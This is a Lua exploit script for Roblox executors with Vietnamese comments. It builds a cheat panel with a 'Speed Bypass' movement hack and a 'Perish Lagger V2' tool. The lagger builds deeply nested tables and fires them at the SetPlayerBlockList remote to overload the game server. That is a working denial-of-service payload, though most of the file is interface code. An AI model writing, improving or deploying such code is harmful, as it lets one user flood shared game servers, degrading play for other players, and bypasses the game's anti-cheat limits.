	ringInner.Position = UDim2.fromOffset(10, 80)
	ringInner.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	ringInner.BackgroundTransparency = 0.25
	ringInner.BorderSizePixel = 0
	ringInner.ZIndex = 4
	corner(ringInner, 12)
	stroke(ringInner, Color3.fromRGB(41, 41, 41), 1)

	local statusLabel = Instance.new("TextLabel", ringInner)
	statusLabel.Size = UDim2.new(1, 0, 0, 14)
	statusLabel.Position = UDim2.fromOffset(0, 8)
	statusLabel.BackgroundTransparency = 1
	statusLabel.Text = "OFFLINE"
	statusLabel.TextColor3 = Color3.fromRGB(200, 200, 200)
	statusLabel.Font = Enum.Font.GothamBold
	statusLabel.TextSize = 10
	statusLabel.ZIndex = 5

	local powerText = Instance.new("TextLabel", ringInner)
	powerText.Size = UDim2.new(1, 0, 0, 36)
	powerText.Position = UDim2.fromOffset(0, 24)
	powerText.BackgroundTransparency = 1
	powerText.Text = "97K"
	powerText.TextColor3 = Color3.fromRGB(255, 255, 255)
	powerText.Font = Enum.Font.GothamBlack
	powerText.TextSize = 28
	powerText.ZIndex = 5

	local timerText = Instance.new("TextLabel", ringInner)
	timerText.Size = UDim2.new(1, 0, 0, 12)
	timerText.Position = UDim2.fromOffset(0, 60)
	timerText.BackgroundTransparency = 1
	timerText.Text = "00:00"
	timerText.TextColor3 = Color3.fromRGB(106, 106, 106)
	timerText.Font = Enum.Font.Gotham
	timerText.TextSize = 10
	timerText.ZIndex = 5

	local powerBox = Instance.new("TextBox", ringInner)
	powerBox.Size = UDim2.new(1, -14, 0, 22)
	powerBox.Position = UDim2.new(0, 7, 1, -28)
	powerBox.BackgroundColor3 = Color3.fromRGB(7, 7, 7)
	powerBox.BorderSizePixel = 0
	powerBox.ClearTextOnFocus = false
	powerBox.Text = tostring(_G.AceRyxBypassPower or 97000)
	powerBox.TextColor3 = Color3.fromRGB(205, 205, 205)
	powerBox.Font = Enum.Font.GothamBold
	powerBox.TextSize = 11
	powerBox.ZIndex = 6
	corner(powerBox, 6)

	local activateButton = Instance.new("TextButton", main)
	activateButton.Size = UDim2.new(1, -18, 0, 40)
	activateButton.Position = UDim2.fromOffset(9, 200)
	activateButton.BackgroundColor3 = Color3.fromRGB(16, 16, 16)
	activateButton.BorderSizePixel = 0
	activateButton.Text = "ACTIVATE"
	activateButton.TextColor3 = Color3.fromRGB(199, 199, 199)
	activateButton.Font = Enum.Font.GothamBold
	activateButton.TextSize = 12
	activateButton.AutoButtonColor = false
	activateButton.ZIndex = 5
	corner(activateButton, 10)

	local closeBtn = Instance.new("TextButton", main)
	closeBtn.Size = UDim2.new(1, -18, 0, 28)
	closeBtn.Position = UDim2.fromOffset(9, 250)
	closeBtn.BackgroundColor3 = Color3.fromRGB(38, 38, 38)
	closeBtn.BorderSizePixel = 0
	closeBtn.Text = "CLOSE"
	closeBtn.TextColor3 = Color3.fromRGB(250, 250, 250)
	closeBtn.Font = Enum.Font.GothamBold
	closeBtn.TextSize = 11
	closeBtn.ZIndex = 5
	corner(closeBtn, 8)

	local discLbl = Instance.new("TextLabel", main)
	discLbl.Size = UDim2.new(1, 0, 0, 22)
	discLbl.Position = UDim2.fromOffset(0, 288)
	discLbl.BackgroundTransparency = 1
	discLbl.Text = "XYRON · Speed Bypass"
	discLbl.TextColor3 = Color3.fromRGB(161, 161, 161)
	discLbl.Font = Enum.Font.GothamBold
	discLbl.TextSize = 11
	discLbl.ZIndex = 5

	-- ===== MINI PANEL (nút -) =====
	local mini = Instance.new("Frame", gui)
	mini.Name = "MiniFrame"
	mini.Size = UDim2.fromOffset(230, 92)
	mini.Position = main.Position
	mini.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	mini.BorderSizePixel = 0
	mini.Active = true
	mini.Visible = false
	mini.ClipsDescendants = true
	mini.ZIndex = 40
	corner(mini, 13)
	stroke(mini, Color3.fromRGB(39, 39, 39), 1.3)

	local miniBg = Instance.new("ImageLabel", mini)
	miniBg.Size = UDim2.new(1, 0, 1, 0)
	miniBg.BackgroundTransparency = 1
	miniBg.Image = bgImg.Image
	miniBg.ScaleType = Enum.ScaleType.Crop
	miniBg.ImageTransparency = 0.4
	miniBg.ZIndex = 40
	corner(miniBg, 13)

	local miniHeader = Instance.new("Frame", mini)
	miniHeader.Size = UDim2.new(1, -6, 0, 31)
	miniHeader.Position = UDim2.fromOffset(3, 3)
	miniHeader.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	miniHeader.BackgroundTransparency = 0.15
	miniHeader.BorderSizePixel = 0
	miniHeader.ZIndex = 42
	corner(miniHeader, 10)

	local miniTitle1 = Instance.new("TextLabel", miniHeader)
	miniTitle1.Size = UDim2.fromOffset(36, 31)
	miniTitle1.Position = UDim2.fromOffset(12, 0)
	miniTitle1.BackgroundTransparency = 1
	miniTitle1.Text = "RYX"
	miniTitle1.TextColor3 = Color3.fromRGB(255, 255, 255)
	miniTitle1.Font = Enum.Font.GothamBold
	miniTitle1.TextSize = 11
	miniTitle1.ZIndex = 44

	local miniTitle2 = Instance.new("TextLabel", miniHeader)
	miniTitle2.Size = UDim2.fromOffset(70, 31)
	miniTitle2.Position = UDim2.fromOffset(44, 0)
	miniTitle2.BackgroundTransparency = 1
	miniTitle2.Text = "BYPASS"
	miniTitle2.TextColor3 = Color3.fromRGB(199, 199, 199)
	miniTitle2.Font = Enum.Font.GothamBold
	miniTitle2.TextSize = 11
	miniTitle2.ZIndex = 44

	-- LOCK cạnh nút + (giống full panel)
	local miniLock = Instance.new("TextButton", miniHeader)
	miniLock.Size = UDim2.fromOffset(48, 22)
	miniLock.Position = UDim2.new(1, -88, 0.5, -11)
	miniLock.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
	miniLock.BorderSizePixel = 0
	miniLock.Text = "LOCK"
	miniLock.TextColor3 = Color3.fromRGB(181, 181, 181)
	miniLock.Font = Enum.Font.GothamBold
	miniLock.TextSize = 9
	miniLock.ZIndex = 46
	miniLock.AutoButtonColor = false
	corner(miniLock, 6)
	stroke(miniLock, Color3.fromRGB(48, 48, 48), 1)

	local unhideBtn = Instance.new("TextButton", miniHeader)
	unhideBtn.Size = UDim2.fromOffset(30, 22)
	unhideBtn.Position = UDim2.new(1, -36, 0.5, -11)
	unhideBtn.BackgroundColor3 = Color3.fromRGB(8, 8, 8)
	unhideBtn.BorderSizePixel = 0
	unhideBtn.Text = "+"
	unhideBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
	unhideBtn.Font = Enum.Font.GothamBold
	unhideBtn.TextSize = 14
	unhideBtn.ZIndex = 45
	unhideBtn.AutoButtonColor = false
	corner(unhideBtn, 7)
	stroke(unhideBtn, Color3.fromRGB(48, 48, 48), 1)

	local miniActivate = Instance.new("TextButton", mini)
	miniActivate.Size = UDim2.new(1, -18, 0, 36)
	miniActivate.Position = UDim2.fromOffset(9, 42)
	miniActivate.BackgroundColor3 = Color3.fromRGB(16, 16, 16)
	miniActivate.BorderSizePixel = 0
	miniActivate.Text = "ACTIVATE"
	miniActivate.TextColor3 = Color3.fromRGB(199, 199, 199)
	miniActivate.Font = Enum.Font.GothamBold
	miniActivate.TextSize = 11
	miniActivate.AutoButtonColor = false
	miniActivate.ZIndex = 42
	corner(miniActivate, 10)

	-- ===== STATE =====
	local active = false
	local locked = false
	local forceSetLocked
	local minimized = false
	local startedAt = 0
	local userWantedActive = false

	local function formatPower(n)
n = tonumber(n) or 97000
if n >= 1000 then return string.format("%dK", math.floor(n / 1000 + 0.5)) end
return tostring(n)
	end

	local function syncActivateUI()
local label = active and "DEACTIVATE" or "ACTIVATE"
local bg = active and Color3.fromRGB(186, 186, 186) or Color3.fromRGB(16, 16, 16)
local tc = active and Color3.fromRGB(255, 255, 255) or Color3.fromRGB(199, 199, 199)
activateButton.Text = label
activateButton.BackgroundColor3 = bg
activateButton.TextColor3 = tc
miniActivate.Text = label
miniActivate.BackgroundColor3 = bg
miniActivate.TextColor3 = tc
statusLabel.Text = active and "ONLINE" or "OFFLINE"
statusLabel.TextColor3 = active and Color3.fromRGB(208, 208, 208) or Color3.fromRGB(200, 200, 200)
	end

	-- setActive: bình thường — KHÔNG nhận diện brainrot / không auto OFF
	local function setActive(state, fromUser)
state = state and true or false
local panelOpen = (main.Visible or mini.Visible) and true or false
if fromUser then
userWantedActive = state
uiWantedActive = state
end
local shouldRun = state and panelOpen
active = shouldRun
uiActive = shouldRun
if active then
startedAt = os.clock()
local n = math.clamp(tonumber(powerBox.Text) or 97000, 1, 999999)
startBypass(n)
else
stopBypass()
timerText.Text = "00:00"
end
syncActivateUI()
-- Lưu trạng thái ON/OFF + panel
pcall(function() saveCfg(main, powerBox.Text) end)
	end

	local function applyBg(idx)
savedBgIndex = math.clamp(tonumber(idx) or 1, 1, #BG_IDS)
local id = BG_IDS[savedBgIndex]
bgImg.Image = "rbxassetid://" .. id
if savedBgIndex == 1 then
 pcall(function()
  local a = getRyxLogoAsset and getRyxLogoAsset()
  if a and a ~= "" then bgImg.Image = a end
 end)
end
miniBg.Image = bgImg.Image
bgButton.Text = "#" .. tostring(savedBgIndex)
saveCfg(main, powerBox.Text)
	end

	local function setMinimized(on)
minimized = on and true or false
uiMinimized = minimized
if minimized then
mini.Position = main.Position
main.Visible = false
mini.Visible = true
else
main.Position = mini.Position
mini.Visible = false
main.Visible = true
end
_G.AceRyxBypassPanelOpen = true
pcall(function() saveCfg(main, powerBox.Text) end)
	end

	-- Events
	activateButton.MouseButton1Click:Connect(function()
setActive(not (userWantedActive or active), true)
	end)
	miniActivate.MouseButton1Click:Connect(function()
setActive(not (userWantedActive or active), true)
	end)

	powerBox.FocusLost:Connect(function()
local n = math.clamp(tonumber(powerBox.Text) or 97000, 1, 999999)
powerBox.Text = tostring(n)
powerText.Text = formatPower(n)
_G.AceRyxBypassPower = n
saveCfg(main, n)
if active then startBypass(n) end
	end)

	kbButton.MouseButton1Click:Connect(function()
waitingForKey = true
kbButton.Text = "..."
	end)

	bgButton.MouseButton1Click:Connect(function()
applyBg((savedBgIndex % #BG_IDS) + 1)
	end)

	local function syncLockUI()
local t = locked and "UNLOCK" or "LOCK"
local bg = locked and Color3.fromRGB(76, 76, 76) or Color3.fromRGB(30, 30, 30)
lockBtn.Text = t
lockBtn.BackgroundColor3 = bg
miniLock.Text = t
miniLock.BackgroundColor3 = bg
	end
	lockBtn.MouseButton1Click:Connect(function()
forceSetLocked(not locked)
pcall(function() saveCfg(main, powerBox and powerBox.Text or "97000") end)
	end)
	miniLock.MouseButton1Click:Connect(function()
forceSetLocked(not locked)
pcall(function() saveCfg(main, powerBox and powerBox.Text or "97000") end)
	end)
	-- Double-check: nếu UI báo UNLOCK mà vẫn locked=true → bấm lại force
	_G.AceSetRyxBypassLock = function(on)
forceSetLocked(on)
	end

	hideBtn.MouseButton1Click:Connect(function() setMinimized(true) end)
	unhideBtn.MouseButton1Click:Connect(function() setMinimized(false) end)

	-- Drag (main + mini) — riêng lock Speed Bypass, không dính St.guiLock
	-- Kéo bằng header / vùng trống; Unlock phải kéo được ngay
	local function makeDrag(frame)
local dragging, dragStart, startPos = false, nil, nil
local UIS_ = UserInputService or UIS or game:GetService("UserInputService")
local function isInteractive(obj)
while obj and obj ~= frame do
if obj:IsA("TextBox") then return true end
if obj:IsA("GuiButton") then
local n = tostring(obj.Name or "")
-- cho phép kéo nếu bấm vào vùng không phải nút chức năng quan trọng
if n == "LockBtn" or n == "MiniLock" or n == "CloseBtn" or n == "HideBtn"
or n == "UnhideBtn" or n == "ActivateBtn" or n == "KbBtn" or n == "BgBtn" then
return true
end
-- TextButton con khác (level...) cũng không bắt đầu drag
return true
end
obj = obj.Parent
end
return false
end
-- Header drag handle: top 36px luôn kéo được khi unlock
local dragPad = frame:FindFirstChild("DragPad")
if not dragPad then
dragPad = Instance.new("TextButton")
dragPad.Name = "DragPad"
dragPad.Size = UDim2.new(1, -100, 0, 36)
dragPad.Position = UDim2.new(0, 0, 0, 0)
dragPad.BackgroundTransparency = 1
dragPad.Text = ""
dragPad.ZIndex = 50
dragPad.AutoButtonColor = false
dragPad.Parent = frame
end
local function beginDrag(input)
if locked then return end
if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then
return
end
dragging = true
dragStart = input.Position
startPos = frame.Position
end
dragPad.InputBegan:Connect(beginDrag)
frame.InputBegan:Connect(function(input)
if locked then return end
if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then
return
end
-- vùng trống (không nút) vẫn kéo
if isInteractive(input.Target) then return end
beginDrag(input)
end)
UIS_.InputChanged:Connect(function(input)
if not dragging then return end
if locked then
dragging = false
return
end
if input.UserInputType ~= Enum.UserInputType.MouseMovement and input.UserInputType ~= Enum.UserInputType.Touch then
return
end
local d = input.Position - dragStart
local np = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
frame.Position = np
if frame == main and mini then mini.Position = np end
if frame == mini and main then main.Position = np end
end)
UIS_.InputEnded:Connect(function(input)
if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then
return
end
if not dragging then return end
dragging = false
pcall(function()
local p = main and main.Position
if p then
savedPos = { xs = p.X.Scale, xo = p.X.Offset, ys = p.Y.Scale, yo = p.Y.Offset }
_G.AceRyxBypassPanelPosition = savedPos
end
saveCfg(main, powerBox and powerBox.Text or "97000")
end)
end)
	end

	forceSetLocked = function(on)
locked = on and true or false
_G.AceRyxBypassLocked = locked
if type(St) == "table" then St.speedBypassLock = locked end
-- bảo đảm Active để nhận input sau unlock
pcall(function()
if main then main.Active = true end
if mini then mini.Active = true end
end)
pcall(syncLockUI)
	end

	makeDrag(main)
	makeDrag(mini)

	-- PC keybind
	UserInputService.InputBegan:Connect(function(input, gpe)
if waitingForKey and input.UserInputType == Enum.UserInputType.Keyboard then
if input.KeyCode ~= Enum.KeyCode.Escape and input.KeyCode ~= Enum.KeyCode.Unknown then
boundKey = input.KeyCode
kbButton.Text = boundKey.Name
waitingForKey = false
saveCfg(main, powerBox.Text)
else
waitingForKey = false
kbButton.Text = boundKey.Name
end
return
end
if gpe then return end
if input.UserInputType == Enum.UserInputType.Keyboard and boundKey and input.KeyCode == boundKey then
-- chỉ toggle khi panel đang hiện (full hoặc mini)
if main.Visible or mini.Visible then
setActive(not (userWantedActive or active), true)
end
end
	end)

	-- Chỉ OFF khi ẩn panel — KHÔNG nhận diện brainrot / WalkSpeed
	RunService.Heartbeat:Connect(function()
local panelOpen = main.Visible or mini.Visible
if not panelOpen then
if active then
active = false
stopBypass()
syncActivateUI()
end
end
	end)

	-- Timer
	RunService.RenderStepped:Connect(function()
if active then
local elapsed = math.floor(os.clock() - startedAt)
timerText.Text = string.format("%02d:%02d", math.floor(elapsed / 60), elapsed % 60)
end
	end)

	local function setPanelVisible(on, opts)
on = on and true or false
opts = type(opts) == "table" and opts or {}
if not on then
-- Ẩn panel → OFF bypass + lưu PanelOpen=false
userWantedActive = false
uiWantedActive = false
if active then setActive(false, false) end
stopBypass()
active = false
uiActive = false
if main and main.Parent then
local p = (minimized and mini or main).Position
savedPos = { xs = p.X.Scale, xo = p.X.Offset, ys = p.Y.Scale, yo = p.Y.Offset }
_G.AceRyxBypassPanelPosition = savedPos
end
main.Visible = false
mini.Visible = false
minimized = false
uiMinimized = false
_G.AceRyxBypassPanelOpen = false
syncActivateUI()
saveCfg(main, powerBox.Text, { PanelOpen = false, Minimized = false, WantedActive = false })
return
end
local sp = _G.AceRyxBypassPanelPosition or savedPos
if type(sp) == "table" then
local pos = UDim2.new(tonumber(sp.xs) or 0.5, tonumber(sp.xo) or -115, tonumber(sp.ys) or 0.35, tonumber(sp.yo) or 0)
main.Position = pos
mini.Position = pos
end
local wantMini = opts.minimized == true or (opts.minimized == nil and savedMinimized == true and opts.fromLoad == true)
minimized = wantMini and true or false
uiMinimized = minimized
if minimized then
main.Visible = false
mini.Visible = true
else
main.Visible = true
mini.Visible = false
end
_G.AceRyxBypassPanelOpen = true
pcall(function()
if gui then
gui.Enabled = true
gui.DisplayOrder = 250
if not gui.Parent then
local parent = (gethui and gethui()) or game:GetService("CoreGui")
gui.Parent = parent
end
end
end)
pcall(function()
saveCfg(main, powerBox and powerBox.Text or "97000", { PanelOpen = true, Minimized = minimized })
end)
-- Restore bypass nếu trước đó đang ON
if opts.restoreActive or (opts.fromLoad and savedWantedActive) then
userWantedActive = true
uiWantedActive = true
setActive(true, false)
end
	end

	_G.AceSetRyxBypassPanelVisible = setPanelVisible
	_G.AceToggleRyxBypassPanel = function()
setPanelVisible(not (main.Visible or mini.Visible))
	end

	closeBtn.MouseButton1Click:Connect(function()
setPanelVisible(false)
	end)

	-- init
	powerText.Text = formatPower(powerBox.Text)
	applyBg(savedBgIndex)
	syncActivateUI()
	-- Tự hiện panel nếu lần trước không ẩn (PanelOpen=true)
	-- No tự mở panel khi ON script — chỉ mở khi Settings Show Panel = true
	_G.AceSetRyxBypassLock = function(on)
locked = on and true or false
_G.AceRyxBypassLocked = locked
pcall(syncLockUI)
	end
	-- sync lock từ St / _G (độc lập Lock UI menu)
	pcall(function()
local wantLock = false
if type(St) == "table" and St.speedBypassLock then wantLock = true end
if _G.AceRyxBypassLocked == true then wantLock = true end
locked = wantLock
syncLockUI()
	end)
	task.defer(function()
task.wait(0.15)
local wantOpen = false
pcall(function()
if type(St) == "table" and St.showSpeedBypassPanel == true then wantOpen = true end
end)
if wantOpen then
pcall(function()
setPanelVisible(true, { fromLoad = true, minimized = false, restoreActive = false })
end)
else
-- luôn ẩn khi load nếu user không ON show
pcall(function()
if main then main.Visible = false end
if mini then mini.Visible = false end
_G.AceRyxBypassPanelOpen = false
saveCfg(main, powerBox and powerBox.Text or "97000", { PanelOpen = false })
end)
end
	end)
	print("[Ryx] XYRONBypass panel loaded (Noxa-style + keybind + minimize + remember open)")
end)



-- ============================================================

-- PERISH LAGGER V2 — isolated function scope (tránh 200 local limit)
task.spawn(function()
	local Players = game:GetService("Players")
	local UserInputService = game:GetService("UserInputService")
	local TweenService = game:GetService("TweenService")
	local CoreGui = game:GetService("CoreGui")
	local HttpService = game:GetService("HttpService")
	local RunService = game:GetService("RunService")
	local Stats = game:GetService("Stats")

	local LP = Players.LocalPlayer
	local PlayerGui = LP:WaitForChild("PlayerGui")
	local ConfigFile = "XYRONPerishLaggerV2.json"

	local NIVELES = {
Low = { poder = 23 },
Mid = { poder = 32 },
High = { poder = 70 },
Ultra = { poder = 90 },
	}
	local ORDER = { "Low", "Mid", "High", "Ultra" }

	local keybind = Enum.KeyCode.M
	local listeningForInput = false
	local laggerActive = false
	local lagThread = nil
	local nivelActual = "Low"
	local ventanaBloqueada = false

	local C = {
BG = Color3.fromRGB(7, 7, 7),
Row = Color3.fromRGB(19, 19, 19),
Card = Color3.fromRGB(28, 28, 28),
Red = Color3.fromRGB(238, 238, 238),
RedDeep = Color3.fromRGB(111, 111, 111),
RedSoft = Color3.fromRGB(242, 242, 242),
RedDark = Color3.fromRGB(56, 56, 56),
Text = Color3.fromRGB(255, 255, 255),
TextDim = Color3.fromRGB(184, 184, 184),
Stroke = Color3.fromRGB(239, 239, 239),
Dark = Color3.fromRGB(5, 5, 5),
Off = Color3.fromRGB(38, 38, 38),
White = Color3.fromRGB(255, 255, 255),
Gray = Color3.fromRGB(128, 128, 128),
Green = Color3.fromRGB(214, 214, 214),
Yellow = Color3.fromRGB(218, 218, 218),
	}

	local function corner(p, r)
local x = Instance.new("UICorner")
x.CornerRadius = UDim.new(0, r or 10)
x.Parent = p
return x
	end
	local function stroke(p, col, th, tr)
local s = Instance.new("UIStroke")
s.Color = col or C.Stroke
s.Thickness = th or 1.2
s.Transparency = tr or 0.35
s.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
s.Parent = p
return s
	end
	local function shineStroke(obj)
local s = stroke(obj, C.Red, 1.4, 0.3)
task.spawn(function()
local t = 0
while s and s.Parent do
local mf = s:FindFirstAncestorOfClass("Frame")
-- slow down when not on-screen heavy parent visible
if mainFrame and not mainFrame.Visible then
task.wait(0.6)
else
t = t + 0.05
s.Transparency = 0.2 + math.sin(t * 1.6) * 0.18
if math.sin(t * 0.8) > 0.7 then s.Color = C.White else s.Color = C.Red end
task.wait(0.06)
end
end
end)
return s
	end
	local function highlight(obj, col)
local g = Instance.new("UIGradient", obj)
g.Color = ColorSequence.new({
ColorSequenceKeypoint.new(0, col or C.Red),
ColorSequenceKeypoint.new(0.5, C.White),
ColorSequenceKeypoint.new(1, col or C.Red),
})
g.Rotation = 25
task.spawn(function()
while g and g.Parent do
if mainFrame and not mainFrame.Visible then
task.wait(0.6)
else
g.Offset = Vector2.new((tick() * 0.35) % 2 - 1, 0)
task.wait(0.06)
end
end
end)
return g
	end
	local function hoverLift(btn, base)
base = base or 0.15
btn.MouseEnter:Connect(function()
TweenService:Create(btn, TweenInfo.new(0.15), { BackgroundTransparency = math.max(0, base - 0.15) }):Play()
end)
btn.MouseLeave:Connect(function()
TweenService:Create(btn, TweenInfo.new(0.15), { BackgroundTransparency = base }):Play()
end)
btn.MouseButton1Down:Connect(function()
TweenService:Create(btn, TweenInfo.new(0.08), { Size = btn.Size - UDim2.new(0, 2, 0, 2) }):Play()
end)
btn.MouseButton1Up:Connect(function()
-- size restore handled by parent layout mostly
end)
	end

	local mainFrame -- forward
	local savedPos = nil
	local v2PanelScale = 70 -- declare early (tránh shadow / nil khi SaveConfig)
	local function SaveConfig()
local data = {
Nivel = nivelActual,
Bloqueado = (_G.AcePerishV2Locked == true),
Locked = (_G.AcePerishV2Locked == true),
Key = keybind.Name,
Scale = math.clamp(tonumber(v2PanelScale) or tonumber(_G.AcePerishV2PanelScale) or 70, 1, 100),
PanelOpen = (_G.AcePerishV2PanelOpen == true),
}
-- Ưu tiên vị trí hiện tại; nếu panel đang ẩn vẫn giữ Pos đã lưu
if mainFrame and mainFrame.Parent and mainFrame.Visible then
local p = mainFrame.Position
data.Pos = { xs = p.X.Scale, xo = p.X.Offset, ys = p.Y.Scale, yo = p.Y.Offset }
_G.AcePerishV2PanelPosition = data.Pos
savedPos = data.Pos
elseif type(_G.AcePerishV2PanelPosition) == "table" then
data.Pos = _G.AcePerishV2PanelPosition
savedPos = data.Pos
elseif type(savedPos) == "table" then
data.Pos = savedPos
end
pcall(function() writefile(ConfigFile, HttpService:JSONEncode(data)) end)
	end

	local function LoadConfig()
pcall(function()
if not (isfile and isfile(ConfigFile)) then return end
local data = HttpService:JSONDecode(readfile(ConfigFile))
nivelActual = data.Nivel or "Low"
if data.Key and Enum.KeyCode[data.Key] then keybind = Enum.KeyCode[data.Key] end
if type(data.Pos) == "table" then
savedPos = data.Pos
_G.AcePerishV2PanelPosition = data.Pos
end
if data.Scale then
v2PanelScale = math.clamp(tonumber(data.Scale) or 70, 1, 100)
_G.AcePerishV2PanelScale = v2PanelScale
end
if data.Locked == true or data.Bloqueado == true then
_G.AcePerishV2Locked = true
end
if data.PanelOpen == true then
_G.AcePerishV2PanelOpen = true
end
end)
	end
	LoadConfig()

	local cachedBomb, cachedPower = nil, nil
	local function buildBomb(poder)
local mainT, spam = {}, {{}}
local z = spam[1]
for i = 1, 25 do local t = {}; table.insert(z, t); z = t end
local max = math.min(12000, (tonumber(poder) or 23) * 50)
for i = 1, max do table.insert(mainT, spam) end
return mainT
	end
	local function fireBomb()
if not cachedBomb or cachedPower ~= NIVELES[nivelActual].poder then
cachedPower = NIVELES[nivelActual].poder
cachedBomb = buildBomb(cachedPower)
end
pcall(function()
game:GetService("RobloxReplicatedStorage").SetPlayerBlockList:FireServer(cachedBomb)
end)
	end

	pcall(function()
for _, parent in ipairs({ CoreGui, PlayerGui }) do
local old = parent:FindFirstChild("Per1shccLaggerV2")
if old then old:Destroy() end
end
	end)

	local screenGui = Instance.new("ScreenGui")
	screenGui.Name = "Per1shccLaggerV2"
	screenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
	screenGui.ResetOnSpawn = false
	screenGui.IgnoreGuiInset = true
	screenGui.DisplayOrder = 60
	pcall(function() if syn and syn.protect_gui then syn.protect_gui(screenGui) end end)
	local okP = pcall(function() screenGui.Parent = CoreGui end)
	if not okP then screenGui.Parent = PlayerGui end

	local W, H = 286, 178

	mainFrame = Instance.new("Frame", screenGui)
	mainFrame.Name = "MainFrame"
	mainFrame.Size = UDim2.new(0, W, 0, H)
	if savedPos then
mainFrame.Position = UDim2.new(
tonumber(savedPos.xs) or 0.14, tonumber(savedPos.xo) or 0,
tonumber(savedPos.ys) or 0.5, tonumber(savedPos.yo) or -H / 2
)
	else
mainFrame.Position = UDim2.new(0.14, 0, 0.5, -H / 2)
	end
	mainFrame.BackgroundColor3 = C.BG
	mainFrame.BackgroundTransparency = 0.08
	mainFrame.BorderSizePixel = 0
	mainFrame.ClipsDescendants = true
	mainFrame.Active = true
	mainFrame.Visible = false -- mở từ menu như V1

	-- Scale V2 panel (dùng v2PanelScale đã LoadConfig)
	v2PanelScale = math.clamp(tonumber(v2PanelScale) or tonumber(_G.AcePerishV2PanelScale) or 70, 1, 100)
	local uiScale = Instance.new("UIScale")
	uiScale.Name = "V2PanelScale"
	uiScale.Scale = v2PanelScale / 100
	uiScale.Parent = mainFrame
	_G.AcePerishV2PanelScale = v2PanelScale
	_G.AceSetPerishV2PanelScale = function(v)
v = math.clamp(tonumber(v) or 70, 1, 100)
v2PanelScale = v
_G.AcePerishV2PanelScale = v
uiScale.Scale = v / 100
pcall(SaveConfig)
	end

	corner(mainFrame, 16)

	-- BACKGROUND IMAGE + TINT (full)
	local bgImg = Instance.new("ImageLabel", mainFrame)
	bgImg.Size = UDim2.new(1, 0, 1, 0)
	bgImg.BackgroundTransparency = 1
	bgImg.Image = "rbxassetid://77503307528071"
	pcall(function()
		local a = getRyxLogoAsset and getRyxLogoAsset()
		if a and a ~= "" then bgImg.Image = a end
	end)
	bgImg.ScaleType = Enum.ScaleType.Crop
	bgImg.ImageTransparency = 0.35
	bgImg.ZIndex = 0
	corner(bgImg, 16)

	local bgTint = Instance.new("Frame", mainFrame)
	bgTint.Size = UDim2.new(1, 0, 1, 0)
	bgTint.BackgroundColor3 = C.Dark
	bgTint.BackgroundTransparency = 0.35
	bgTint.BorderSizePixel = 0
	bgTint.ZIndex = 0
	corner(bgTint, 16)
	local tintGrad = Instance.new("UIGradient", bgTint)
	tintGrad.Rotation = 120
	tintGrad.Color = ColorSequence.new({
ColorSequenceKeypoint.new(0, C.RedDeep),
ColorSequenceKeypoint.new(0.55, C.BG),
ColorSequenceKeypoint.new(1, C.Red),
	})
	tintGrad.Transparency = NumberSequence.new({
NumberSequenceKeypoint.new(0, 0.35),
NumberSequenceKeypoint.new(0.5, 0.75),
NumberSequenceKeypoint.new(1, 0.4),
	})
	task.spawn(function()
while tintGrad and tintGrad.Parent do
tintGrad.Rotation = (tintGrad.Rotation + 0.4) % 360
task.wait(0.05)
end
	end)

	shineStroke(mainFrame)

	-- PARTICLES (full)
	local particles = {}
	for i = 1, 26 do
local p = Instance.new("Frame", mainFrame)
p.BorderSizePixel = 0
p.BackgroundColor3 = (i % 3 == 0) and C.White or C.RedSoft
local s = 1 + math.random() * 2
p.Size = UDim2.new(0, s, 0, s)
p.Position = UDim2.new(math.random(), 0, math.random(), 0)
p.BackgroundTransparency = 0.25 + math.random() * 0.5
p.ZIndex = 1
corner(p, 99)
table.insert(particles, {
frame = p,
base = p.BackgroundTransparency,
timer = 1.5 + math.random() * 2.5,
elapsed = 0,
})
	end
	task.spawn(function()
while mainFrame and mainFrame.Parent do
if not mainFrame.Visible then
task.wait(0.5)
else
for _, d in ipairs(particles) do
local fr = d.frame
if fr and fr.Parent then
d.elapsed = d.elapsed + 0.1
fr.Position = fr.Position + UDim2.new(0, 0, 0, -0.25)
if fr.Position.Y.Scale < 0 then
fr.Position = UDim2.new(math.random(), 0, 1, 0)
end
if d.elapsed >= d.timer then
d.elapsed = 0
d.timer = 1.5 + math.random() * 2.5
TweenService:Create(fr, TweenInfo.new(0.5), { BackgroundTransparency = 1 }):Play()
task.delay(0.2, function()
if not d.frame or not d.frame.Parent then return end
d.frame.Position = UDim2.new(math.random(), 0, math.random(), 0)
local ns = 1 + math.random() * 2
d.frame.Size = UDim2.new(0, ns, 0, ns)
TweenService:Create(d.frame, TweenInfo.new(0.5), { BackgroundTransparency = d.base }):Play()
end)
end
end
end
task.wait(0.1)
end -- else/if
end -- while
	end) -- particle task.spawn

	-- HEADER
	local header = Instance.new("Frame", mainFrame)
	header.Size = UDim2.new(1, 0, 0, 48)
	header.BackgroundTransparency = 1
	header.ZIndex = 3

	local av = Instance.new("ImageLabel", header)
	av.Size = UDim2.new(0, 30, 0, 30)
	av.Position = UDim2.new(0, 12, 0, 9)
	av.BackgroundColor3 = C.RedDeep
	av.Image = "rbxthumb://type=AvatarHeadShot&id=" .. LP.UserId .. "&w=150&h=150"
	av.ScaleType = Enum.ScaleType.Crop
	av.ZIndex = 3
	corner(av, 9)
	stroke(av, C.Red, 1, 0.4)

	local title = Instance.new("TextLabel", header)
	title.BackgroundTransparency = 1
	title.Position = UDim2.new(0, 50, 0, 8)
	title.Size = UDim2.new(0, 150, 0, 19)
	title.Font = Enum.Font.GothamBlack
	title.Text = "XYRONUser V2"
	title.TextColor3 = C.White
	title.TextSize = 18
	title.TextXAlignment = Enum.TextXAlignment.Left
	title.ZIndex = 3
	highlight(title, C.Red)

	local subtitle = Instance.new("TextLabel", header)
	subtitle.BackgroundTransparency = 1
	subtitle.Position = UDim2.new(0, 50, 0, 26)
	subtitle.Size = UDim2.new(0, 170, 0, 12)
